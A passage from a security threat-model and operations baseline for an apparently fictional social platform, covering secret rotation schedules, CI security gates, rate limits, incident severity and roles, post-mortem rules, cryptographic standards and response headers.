| -------------------------------- | ------------------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------- | --------------------------------------------------- |
| JWT signing key (RS256)          | 90 days, immediate on suspicion             | Dual-key JWKS: new `kid` published and used for signing; the previous key remains valid for verification for 24 h (> access-token TTL), then removed                    | None — no forced logout                             |
| CDN signed-URL key               | 180 days                                    | CloudFront key group holds two keys; issuer signs with the newest; old key retired after 1 h (> max URL TTL)                                                            | None                                                |
| Database application credentials | 30 days                                     | Secrets Manager rotation Lambda with the two-user strategy (`nexora_app_a` / `nexora_app_b`); pods pick up the new value within 15 minutes; connections drain naturally | None                                                |
| Database master credential       | 90 days                                     | Same rotation function; master is used only by migrations and break-glass                                                                                               | Migration window only                               |
| Third-party API keys             | 180 days, or immediately on provider notice | Manual runbook per provider; both keys valid during overlap where the provider supports it                                                                              | Provider-specific                                   |
| Web/Admin session secrets        | 90 days                                     | Two-secret list: sign with the first, accept both; old removed after the absolute session lifetime (8 h)                                                                | None                                                |
| KMS CMKs                         | Annual automatic                            | AWS-managed key rotation; old key versions retained for decryption                                                                                                      | None                                                |
| Cursor HMAC key                  | 30 days                                     | Two-key acceptance window of 1 h (> cursor TTL)                                                                                                                         | In-flight cursors keep working                      |
| Contact-discovery pepper         | 365 days                                    | Rotating invalidates cached contact hashes; clients re-hash on next sync                                                                                                | Discovery unavailable for the sync interval         |
| Data-encryption key (SecretBox)  | 365 days, immediate on suspicion            | Keyring: every ciphertext names its key id; add a key, switch `active-key-id`, re-seal with `SecretReencryptionWorker`, retire after backup retention (RUNBOOKS RB-31)  | None; old and new keys both open during the re-seal |
| Staff passwords                  | No forced expiry (NIST SP 800-63B)          | Forced reset only on compromise indicators                                                                                                                              | —                                                   |
| Any secret after an incident     | Immediately                                 | `docs/operations/INCIDENT_RESPONSE.md` credential-rotation checklist                                                                                                    | Documented per secret                               |

Rotation is **verified, not assumed**: a weekly job (`SecretAgeAuditWorker`) lists every managed
secret with its `LastRotatedDate` and opens a ticket for anything past its interval; a dashboard
panel shows oldest-secret age per environment.

### 8.4 Local development story

```bash
cp .env.example .env          # then edit only what you need
pnpm infra:up                 # postgres, redis, minio, mailpit, otel-collector
pnpm bootstrap                # migrations + seed data + minio buckets
pnpm backend:run              # spring boot, local profile
pnpm dev:web                  # next.js
```

Rules that make local development safe:

- Local secrets are obviously fake and low-value (`nexora_local_only`, `CHANGE_ME_...`). They are
  rejected by the `staging`/`production` profiles.
- No developer needs production credentials to build or test any feature. Anything that would
  require them is behind a provider abstraction with a `log`/`noop` implementation
  (`NEXORA_MAIL_PROVIDER=log`, `NEXORA_SMS_PROVIDER=log`, `NEXORA_PUSH_PROVIDER=noop`,
  `NEXORA_MALWARE_SCANNER=noop`).
- Production data is never copied to a developer machine. Staging is seeded with synthetic data
  from `database/seeds`, generated by `scripts/seed-synthetic.ts`.
- Read-only production database access exists only via break-glass with a recorded session and an
  attached incident ticket.
- `NEXORA_BOOTSTRAP_ADMIN_ENABLED` is honoured only when `NEXORA_ENV` ∈ {`local`, `test`}; the
  application refuses to start if it is `true` in staging or production.

### 8.5 Secret-leak response

1. Revoke first, investigate second. Rotate the exposed credential immediately.
2. Assume the secret is public from the moment of exposure, regardless of repository visibility.
3. Purge from history only after rotation (history rewriting is slow and does not un-leak).
4. Search the audit and access logs for use of the credential in the exposure window.
5. File a SEV assessment (§10) — a leaked Tier 0 secret is SEV1 by definition.

---

## 9. Security testing requirements

Every item below is a **gate**, not a suggestion. The column "Blocks" states what fails.

### 9.1 Pipeline gates

| Check                   | Tool                                                                                                                                                                                                                      | Scope                     | Frequency                               | Blocks                                                                            |
| ----------------------- | ------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------- | --------------------------------------- | --------------------------------------------------------------------------------- |
| SAST — Java             | Semgrep (`.semgrep/` ruleset: `nexora-no-sql-concat`, `nexora-no-dynamic-pattern-compile`, `nexora-no-nested-quantifier`, `nexora-no-raw-http-client`, `nexora-require-authz-annotation`) + SpotBugs with `find-sec-bugs` | `backend/**`              | Every PR + nightly on `main`            | PR merge on any HIGH; nightly HIGH pages the on-call                              |
| SAST — TypeScript       | ESLint with `eslint-plugin-security`, `eslint-plugin-react` (no `dangerouslySetInnerHTML`), plus Semgrep TS rules                                                                                                         | `apps/**`, `packages/**`  | Every PR                                | PR merge on any error                                                             |
| SAST — Dart             | `dart analyze` with the `nexora_lints` package, custom rule banning `WebView` with `javascriptMode: unrestricted` on untrusted content                                                                                    | `apps/mobile`             | Every PR                                | PR merge                                                                          |
| Dependency scanning     | `pnpm audit --audit-level=high`, OWASP Dependency-Check for Maven, GitHub Dependabot alerts, `dependency-review-action` on PRs                                                                                            | All manifests             | Every PR + daily                        | PR merge on new HIGH/CRITICAL; daily findings become tickets with the SLA in §9.4 |
| Supply-chain policy     | Actions pinned to commit SHAs, `minimumReleaseAge: 3 days` for new npm versions, lockfile-only installs (`--frozen-lockfile`)                                                                                             | Repo                      | Every PR                                | PR merge                                                                          |
| SBOM                    | CycloneDX for Maven and pnpm, attached to every release artefact                                                                                                                                                          | Release builds            | Per release                             | Release publish                                                                   |
| Container scanning      | Trivy (`--severity HIGH,CRITICAL --ignore-unfixed`) on every image; base images pinned by digest; weekly rebuild to absorb base patches                                                                                   | `infrastructure/docker/*` | Every image build + weekly              | Release build on HIGH/CRITICAL                                                    |
| Secret scanning         | gitleaks (pre-commit hook + CI full-history scan) and GitHub push protection                                                                                                                                              | Repo, all history         | Every push                              | Push and PR                                                                       |
| IaC scanning            | `tfsec` + `checkov` on `infrastructure/terraform`, `kube-score` on Kubernetes manifests                                                                                                                                   | Infra                     | Every PR                                | PR merge on HIGH                                                                  |
| License scanning        | `license-checker` (npm) + Maven license plugin against an allowlist                                                                                                                                                       | All deps                  | Every PR                                | PR merge on a copyleft violation                                                  |
| Authorization coverage  | `EndpointAuthorizationCoverageTest` — enumerates every controller method and fails if any lacks an authorization declaration                                                                                              | `backend/api`             | Every build                             | Build                                                                             |
| Architecture rules      | ArchUnit: module boundary rules (canonical §4), no `role` in request payloads, `web` must not use `infrastructure`, no `System.out`, no cross-module JPA relations                                                        | `backend/**`              | Every build                             | Build                                                                             |
| Authorization behaviour | Per-module authorization test suites (`*AuthorizationTest`) — the visibility matrix in §7.7                                                                                                                               | `backend/api`             | Every build                             | Build                                                                             |
| DAST                    | OWASP ZAP baseline + authenticated active scan against staging (two authenticated roles: `USER` and `MODERATOR`), API-driven from the OpenAPI document                                                                    | staging                   | Nightly, and on every release candidate | Release candidate promotion on any HIGH                                           |
| Fuzzing                 | jqwik property tests for content parsing, cursor decoding, and media header parsing; `jazzer` fuzz target for `LinearScanner` run for 10 minutes nightly                                                                  | `backend/**`              | Nightly                                 | Nightly failure pages the owning team                                             |
| Load/abuse simulation   | k6 scenarios: credential-stuffing burst, cursor-walk scrape, DM fan-out, media upload flood — assert that limiters engage and that p99 latency for legitimate traffic stays within SLO                                    | staging                   | Weekly + pre-release                    | Release sign-off                                                                  |
| Privacy regression      | `PrivacyDecisionServiceMatrixTest` — every setting × every relationship; fails when a new enum value is unhandled                                                                                                         | `backend/api`             | Every build                             | Build                                                                             |
| Audit coverage          | `AuditCoverageForPrivilegedReadsTest` — every method annotated `@Privileged` must emit an audit event                                                                                                                     | `backend/api`             | Every build                             | Build                                                                             |

### 9.2 Manual testing

| Activity                   | Cadence                                                                            | Scope                                                                                                           | Output                                                                                          |
| -------------------------- | ---------------------------------------------------------------------------------- | --------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------------------- |
| External penetration test  | Annually, and before any launch in a new market                                    | Full grey-box: web, mobile, API, staff plane, with test accounts at `USER`, `CREATOR`, `MODERATOR`, `ADMIN`     | Report + tracked remediation tickets with §9.4 SLAs; retest of all HIGH/CRITICAL within 30 days |
| Targeted pentest           | On any major change to authentication, authorization, payments, or the staff plane | The changed surface                                                                                             | Same                                                                                            |
| Internal red-team exercise | Semi-annually                                                                      | One scenario per exercise, drawn from personas P2/P3/P5/P6; P5 (insider) must be exercised at least once a year | Detection-gap findings; each gap becomes a detection ticket                                     |
| Threat-model review        | Quarterly, plus on any new trust boundary, datastore, or third-party processor     | This document                                                                                                   | Updated tables; new threats get IDs                                                             |
| Access review              | Quarterly                                                                          | Every staff role assignment (`RBAC_MATRIX.md#access-review`)                                                    | Revocations executed within 5 business days                                                     |
| Bug bounty / VDP           | Continuous once public                                                             | Public scope with a safe-harbour policy, `security.txt` published, triage SLA 3 business days                   | Rewards per severity band                                                                       |
| Tabletop incident exercise | Semi-annually                                                                      | One SEV1 scenario end-to-end, including comms                                                                   | Runbook corrections                                                                             |
| Restore drill              | Quarterly                                                                          | Restore PostgreSQL to a point in time in an isolated account; verify integrity and RTO/RPO                      | Documented restore time                                                                         |

### 9.3 Rate-limit and WAF baseline (the numbers under test)

| Surface                                                          | Key            | Limit                                                                                                                                        | Response                                    |
| ---------------------------------------------------------------- | -------------- | -------------------------------------------------------------------------------------------------------------------------------------------- | ------------------------------------------- |
| `POST /auth/login`                                               | account        | 5 fails / 15 min, then lock 15 min with exponential backoff                                                                                  | `429 RATE_LIMITED`                          |
| `POST /auth/login`                                               | IP             | 20 fails / 10 min                                                                                                                            | `429`                                       |
| `POST /auth/signup`                                              | IP             | 3 / hour                                                                                                                                     | `429`                                       |
| `POST /auth/signup`                                              | /24            | 10 / hour                                                                                                                                    | `429`                                       |
| `POST /auth/password-reset`                                      | account + IP   | 3 / hour                                                                                                                                     | `202` (uniform) but no email beyond the cap |
| `POST /auth/mfa/verify`                                          | session        | 5 / 10 min                                                                                                                                   | `429`, then session invalidated             |
| `POST /auth/webauthn/login/options`, `POST /auth/webauthn/login` | IP + device    | 10 / 10 min (`passkey.signin`), fail-closed; both routes share the bucket                                                                    | `429`                                       |
| `POST /auth/webauthn/login/options`, `POST /auth/webauthn/login` | IP             | 60 / 10 min (`passkey.signin.ip`), fail-closed; bounds device-id rotation                                                                    | `429`                                       |
| `POST /posts`                                                    | user           | 30 / hour (T1), 100 / hour (T3)                                                                                                              | `429`                                       |
| `POST /comments`                                                 | user           | 60 / hour (T1)                                                                                                                               | `429`                                       |
| `POST /messages`                                                 | user           | see §7.4                                                                                                                                     | `429` / `403`                               |
| `POST /follows`                                                  | user           | see §7.3                                                                                                                                     | `429`                                       |
| `POST /reports`                                                  | user           | 30 / day                                                                                                                                     | `429`                                       |
| `POST /invites`                                                  | user           | 20 / day (`invite.create`)                                                                                                                   | `429`                                       |
| `GET /invites/{token}`                                           | IP             | 60 / hour (`invite.lookup.ip`); tokens are 128 random bits, so this bounds name harvesting from leaked links, not guessing                   | `429`                                       |
| `GET` list endpoints                                             | identity       | read budgets in §7.5                                                                                                                         | `429` with `Retry-After`                    |
| `POST /media/upload-ticket`                                      | user           | 100 / day (T1), 500 / day (T3)                                                                                                               | `429`                                       |
| `GET /media/gifs/search`, `/trending`                            | user           | 300 / hour (`gif.search`); protects the deployment's single third-party GIF provider quota. `POST /media/gifs/import` spends `upload.ticket` | `429`                                       |
| `POST /translations`                                             | user           | 300 / hour (`translation`, fails open); protects the deployment's single third-party translation provider quota                              | `429`                                       |
| `POST /analytics/events`                                         | user or device | 600 batches / hour                                                                                                                           | `429`. **Fails closed** — see note below    |
| Any `/api/v1/**`                                                 | IP (edge)      | 2 000 / 5 min                                                                                                                                | WAF block                                   |
| Any `/api/v1/admin/**`                                           | staff identity | 600 / 5 min                                                                                                                                  | `429` + security event                      |
| WAF managed rules                                                | —              | Core rule set, Known Bad Inputs, IP Reputation, Anonymous IP list (count-then-block), Bot Control on signup/login/search                     | Block or challenge                          |

**Why analytics ingestion is the one product path that fails closed.** Every other product limiter here
fails open, because it protects the system from users and the cost of a false positive is somebody who
cannot post. Analytics ingestion inverts both halves of that: what needs protecting is a partitioned,
high-volume table, so an open failure during a Redis outage removes the only brake on writes to it and
turns a cache incident into a database one — and the cost of a false positive is a lost metric datapoint,
on a path that by design the user must never notice. 600 batches an hour is roughly 2.5× a single active
device's flush cadence, leaving headroom for several devices and for a queue draining after time offline.

Note the residual gap, which is not fixable in the application: an **anonymous** caller is bucketed by
`X-Nexora-Device-Id`, which is client-supplied, so rotating it defeats this limiter. Anonymous ingestion
volume is bounded by the edge rules above, which is where per-IP limiting belongs. The per-actor limiter
exists to stop one authenticated account monopolising the write path, and it does that.

### 9.4 Vulnerability remediation SLA

| Severity | Definition                                                                                                 | Fix SLA  | Interim                                                 |
| -------- | ---------------------------------------------------------------------------------------------------------- | -------- | ------------------------------------------------------- |
| Critical | Unauthenticated RCE, mass data exposure, authentication bypass, Tier 0 secret exposure                     | 24 hours | Mitigate at the edge or disable the feature immediately |
| High     | Authenticated privilege escalation, IDOR exposing Tier 1 data, stored XSS, SSRF reaching internal services | 7 days   | Feature flag off, or rate limit hard                    |
| Medium   | Enumeration, missing hardening header, verbose error, DoS requiring authentication                         | 30 days  | Track and monitor                                       |
| Low      | Defence-in-depth gaps, outdated dependency with no reachable path                                          | 90 days  | Batch into maintenance                                  |

---

## 10. Incident response

Full operational runbook: `docs/operations/INCIDENT_RESPONSE.md`. This section defines the ladder,
the roles, and the non-negotiables.

### 10.1 Severity ladder

| Sev      | Definition                                                                                                                                                                                                                                   | Examples                                                                                                                                       | Page                                                                                | Ack             | Mitigation target               | Comms                                                                                                                                                                                                       |
| -------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------------------------------------------------------------------------------- | ----------------------------------------------------------------------------------- | --------------- | ------------------------------- | ----------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| **SEV1** | Confirmed or highly likely compromise of Tier 0 assets, mass unauthorized access to Tier 1 data, platform-wide outage, or active child-safety emergency requiring immediate law-enforcement referral                                         | JWT signing key leaked; database exfiltration; auth bypass in production; full API outage; CSAM distribution campaign in progress              | Immediate page to Security on-call **and** Engineering on-call **and** exec sponsor | 5 min           | 1 hour to contain               | Exec sponsor + Legal + Comms engaged within 30 min; user notification decision within 24 h; regulator notification assessed against each market's clock (EU/UK GDPR 72 h, India DPDP as advised by counsel) |
| **SEV2** | Confirmed unauthorized access to a bounded set of Tier 1 data, exploitable vulnerability in production with no confirmed exploitation, insider-abuse finding, major feature outage, moderation queue breach of SLA for a severity-5 category | IDOR exposing private posts; a moderator reading DMs without a case; messaging down; appeal backlog past 7 days on child-safety-adjacent cases | Page Security on-call + owning team lead                                            | 15 min          | 4 hours to contain, 24 h to fix | Internal incident channel; affected-user notification decision within 72 h; T&S lead informed for any abuse-related SEV2                                                                                    |
| **SEV3** | Degradation or a vulnerability with limited impact and a compensating control in place; single-account compromise; policy-violating staff action with no data exposure                                                                       | Rate limiter misconfigured; DAST HIGH on staging; one account taken over; stale staff access found in review                                   | Ticket + notify on-call in business hours                                           | 1 business hour | 7 days                          | Internal only; account owner notified for takeover                                                                                                                                                          |
| **SEV4** | Hygiene and low-risk findings                                                                                                                                                                                                                | Missing header, low-severity dependency alert, log noise                                                                                       | Ticket                                                                              | 1 business day  | 30–90 days per §9.4             | None                                                                                                                                                                                                        |

Anyone may declare an incident. **Over-declaring is explicitly encouraged**; downgrading is a
normal, blameless action taken by the Incident Commander.

### 10.2 Roles

| Role                    | Who                                                    | Responsibility                                                                        |
| ----------------------- | ------------------------------------------------------ | ------------------------------------------------------------------------------------- |
| Incident Commander (IC) | Security on-call for SEV1/2; owning team lead for SEV3 | Owns the incident. Makes decisions. Does not fix things personally                    |
| Operations Lead         | Engineering on-call                                    | Executes mitigation, deploys, rollbacks, credential rotation                          |
| Communications Lead     | Support/Comms rota                                     | Status page, in-product notices, user emails, press                                   |
| Scribe                  | Assigned by IC                                         | Timestamped timeline in the incident channel; the timeline is the post-mortem's spine |
| Legal/Privacy Counsel   | On-call counsel                                        | Notification obligations per market, evidence preservation, law-enforcement interface |
| T&S Lead                | On-call T&S                                            | Any incident involving user safety, harassment campaigns, or child safety             |
| Executive Sponsor       | On-call exec                                           | External commitments, resourcing, go/no-go on user notification                       |

On-call is a paged rota with a documented escalation path: primary (5 min), secondary (10 min),
lead (15 min), exec (30 min). Security and Engineering rotas are separate so a security incident
during an outage does not have one human doing both.

### 10.3 Lifecycle

```
Detect ──> Declare ──> Triage ──> Contain ──> Eradicate ──> Recover ──> Post-mortem ──> Verify fixes
   │           │           │          │             │            │            │              │
 alerts,    anyone,     assign     stop the      remove       restore     blameless      close only
 reports,   any sev     IC +       bleeding:     the cause,   service,    write-up       when every
 audit      declared    roles,     revoke,       patch,       confirm     within         action item
 anomaly,   in the      set sev,   block,        rotate,      integrity,  5 business     is shipped
 bounty     channel     open       flag off,     purge        watch       days           or explicitly
                        timeline   isolate       access                                   dropped
```

Non-negotiables during an incident:

1. **Preserve evidence before you clean up.** Snapshot volumes, export the relevant audit range,
   copy logs to the incident bucket (Object Lock) _before_ rotating or redeploying.
2. **Revoke before you investigate** when a credential may be exposed. Availability of the
   attacker's access is not worth the forensic convenience.
3. **One channel, one timeline.** All decisions land in the incident channel with timestamps.
4. **No speculation externally.** The Communications Lead is the only external voice.
5. **Do not blame a person in any artefact.** The post-mortem examines the system.

### 10.4 Communications matrix

| Audience                                 | Trigger                                                                                   | Channel                                           | Owner                        | Timing                                                                            |
| ---------------------------------------- | ----------------------------------------------------------------------------------------- | ------------------------------------------------- | ---------------------------- | --------------------------------------------------------------------------------- |
| Internal all-hands                       | SEV1/SEV2 declared                                                                        | Incident channel + email                          | IC                           | At declaration, then hourly (SEV1) / every 4 h (SEV2)                             |
| Affected users                           | Confirmed unauthorized access to their data, or account action taken for their protection | In-product notice + email to the verified address | Comms Lead with Legal review | SEV1 within 24 h of confirmation; SEV2 within 72 h                                |
| All users                                | Platform-wide outage or platform-wide security action (e.g. forced re-authentication)     | Status page + in-product banner                   | Comms Lead                   | Within 1 h of decision                                                            |
| Regulators                               | Per market obligation, on counsel's determination                                         | Formal channel per market                         | Legal                        | GDPR/UK 72 h from awareness; India DPDP per counsel; US state laws per counsel    |
| Law enforcement / child-safety authority | Child-safety content or credible imminent-harm threat                                     | Established reporting channel                     | T&S Lead + Legal             | Immediately; child safety escalation bypasses all queues (`MODERATION_SYSTEM.md`) |
| App stores / platform partners           | Incident affecting a shipped client                                                       | Partner portal                                    | Engineering Lead             | Per partner requirement                                                           |

### 10.5 Post-mortem rule

**Every SEV1 and SEV2 gets a written, blameless post-mortem published internally within 5 business
days. No exceptions.** SEV3 gets one when it recurs twice in a quarter or when the IC requests it.

Required sections:

1. One-paragraph summary a non-engineer can read.
2. Impact: who and what was affected, in numbers, and what data was involved.
3. Timeline: detection → declaration → containment → recovery, with timestamps.
4. Root cause, expressed as a chain of contributing conditions rather than a single culprit.
5. What worked (keep this section honest — it protects the controls that earned their cost).
6. What did not work, including detection gaps and missing runbook steps.
7. Action items: each with a single named owner, a due date, and a severity-based SLA. Detection
   gaps get an action item even when the vulnerability is fixed.
8. Threat-model delta: which rows in §4 or §6 change, or a statement that none do.

Rules of the rule:

- An incident is not closed until every action item is shipped, or explicitly dropped with a
  documented rationale approved by the IC and the owning lead.
- Action items are tracked in the normal backlog with a `post-mortem` label and are reviewed
  monthly by Engineering and Security leads. Overdue items are escalated to the exec sponsor.
- If a post-mortem produces no change to this threat model, tests, or detections, that is treated
  as a signal the analysis was too shallow, and the IC re-opens it.

---

## 11. Appendix

### 11.1 Cryptographic standards

| Purpose                                    | Algorithm                                                                               | Notes                                                                                                                                                          |
| ------------------------------------------ | --------------------------------------------------------------------------------------- | -------------------------------------------------------------------------------------------------------------------------------------------------------------- |
| Password hashing                           | Argon2id, m=19 456 KiB, t=2, p=1, 16-byte salt, 32-byte output                          | Parameters from `.env.example`; re-tuned annually against a 100 ms target on production hardware; hashes carry their parameters so rehash-on-login is possible |
| Token signing                              | RS256 (2048-bit) in staging/production; HS256 permitted only in `local`/`test`          | `NEXORA_JWT_ALGORITHM`; the application refuses to start with HS256 when `NEXORA_ENV` ∈ {staging, production}                                                  |
| Random values (tokens, cursors, CSRF, ids) | `SecureRandom` (`NativePRNGNonBlocking`), 256-bit for secrets, UUIDv7 for ids           | Never `java.util.Random`; ArchUnit-enforced                                                                                                                    |
| MAC                                        | HMAC-SHA256 for cursors and internal signatures                                         | Constant-time comparison via `MessageDigest.isEqual`                                                                                                           |
| Hashing for lookup (email/phone/contact)   | SHA-256 over `normalizedValue + serverPepper`                                           | Pepper in Secrets Manager; lookup columns are indexed on the hash, not the plaintext                                                                           |
| Content fingerprints                       | SHA-256 (exact duplicate), SimHash-64 (near-duplicate text), pHash (perceptual image)   | Fingerprints are not secrets but are treated as Tier 2                                                                                                         |
| Transport                                  | TLS 1.2 minimum, TLS 1.3 preferred, HSTS with preload; internal hop CDN→origin also TLS | No plaintext hop anywhere in production                                                                                                                        |
| At rest                                    | AES-256 via KMS CMKs (RDS, S3, EBS, backups, audit archive)                             | Per-data-class keys, §8.1                                                                                                                                      |

### 11.2 Response header baseline (`apps/web`, `apps/admin`, API)

```
Strict-Transport-Security: max-age=63072000; includeSubDomains; preload
Content-Security-Policy: default-src 'self'; script-src 'self' 'nonce-{n}' 'strict-dynamic';
  style-src 'self' 'nonce-{n}'; img-src 'self' https://cdn.nexora.example data:;
  media-src 'self' https://cdn.nexora.example; connect-src 'self' https://api.nexora.example
  wss://api.nexora.example; font-src 'self'; object-src 'none'; base-uri 'none';
  frame-ancestors 'none'; form-action 'self'; upgrade-insecure-requests
X-Content-Type-Options: nosniff
Referrer-Policy: strict-origin-when-cross-origin
Permissions-Policy: camera=(), microphone=(), geolocation=(), payment=()
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-site
Cache-Control: private, no-store        # on all /api/v1/** and all authenticated pages
X-Robots-Tag: noindex, nofollow          # when privacy.search_engine_indexing = false
```

`X-Frame-Options` is intentionally omitted in favour of `frame-ancestors 'none'`; `X-XSS-Protection`
is intentionally omitted (deprecated, harmful).

### 11.3 Security telemetry — what must be alertable

| Signal                                            | Threshold                                 | Route                                           |
| ------------------------------------------------- | ----------------------------------------- | ----------------------------------------------- |
| Login failure rate                                | > 5× 7-day baseline over 10 min           | Security on-call                                |
| Distinct accounts failing login from one ASN      | > 200 / hour                              | Security on-call (credential stuffing)          |
| Refresh-token reuse detections                    | > 20 / hour                               | Security on-call                                |
| `403`/`404`-on-private-resource rate per identity | > 500 / hour                              | Automated read-budget cut + case                |
| Signup rate                                       | > 3× baseline over 15 min                 | T&S + Security                                  |
| Staff read of a `sensitive_account`               | Any                                       | Immediate page to Security                      |
| Staff read without an attached case               | Any, for roles below `TRUST_SAFETY_ADMIN` | Daily review queue; weekly report               |
| Audit hash-chain verification failure             | Any                                       | Immediate page, SEV1 candidate                  |
| Bulk enforcement over 200 accounts / 24 h         | Any                                       | T&S lead approval required                      |
| SSRF deny-list rejections                         | > 50 / hour                               | Security review (probing)                       |
| Media rejection rate                              | > 20 % of uploads over 30 min             | Engineering (possible pipeline break or attack) |
| Secret age past rotation interval                 | Any                                       | Weekly ticket + dashboard                       |
| WAF block rate                                    | > 10× baseline                            | Edge review                                     |

### 11.4 Change log

| Date       | Change                                                                                                       |
| ---------- | ------------------------------------------------------------------------------------------------------------ |
| 2026-08-27 | Initial baseline: six trust boundaries, seven personas, T-01…T-35, secrets policy, testing gates, SEV ladder |
| 2026-09-29 | T-36 passwordless passkey sign-in (brief §6); `passkey.signin` / `passkey.signin.ip` limits in §9.3          |
